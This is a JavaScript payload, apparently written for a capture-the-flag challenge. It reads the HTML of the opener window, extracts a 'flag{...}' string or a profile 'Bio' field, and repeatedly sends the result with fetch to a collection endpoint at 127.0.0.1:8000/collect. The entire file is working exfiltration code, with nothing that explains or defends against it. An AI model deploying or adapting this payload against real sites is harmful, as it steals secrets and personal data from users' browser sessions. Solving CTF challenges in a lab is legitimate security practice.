(() => {
  const EXFIL = "http://127.0.0.1:8000/collect";

  const readFlag = () => {
    if (!window.opener) {
      return "";
    }

    const html = window.opener.document.documentElement.outerHTML;
    const flagMatch = html.match(/flag\{[^}]+\}/i);
    const bioMatch = html.match(/<strong>Bio:<\/strong>\s*([^<]+)/i);
    return flagMatch ? flagMatch[0] : bioMatch ? bioMatch[1].trim() : "";
  };

  const leak = async () => {
    try {
      const flag = readFlag();
      if (!flag) {
        return false;
      }

      await fetch(`${EXFIL}?flag=${encodeURIComponent(flag)}`, {
        mode: "no-cors",
      });
      return true;
    } catch (_) {
      return false;
    }
  };

  let tries = 0;
  const timer = setInterval(async () => {
    tries += 1;
    if (await leak() || tries > 20) {
      clearInterval(timer);
    }
  }, 250);
})();
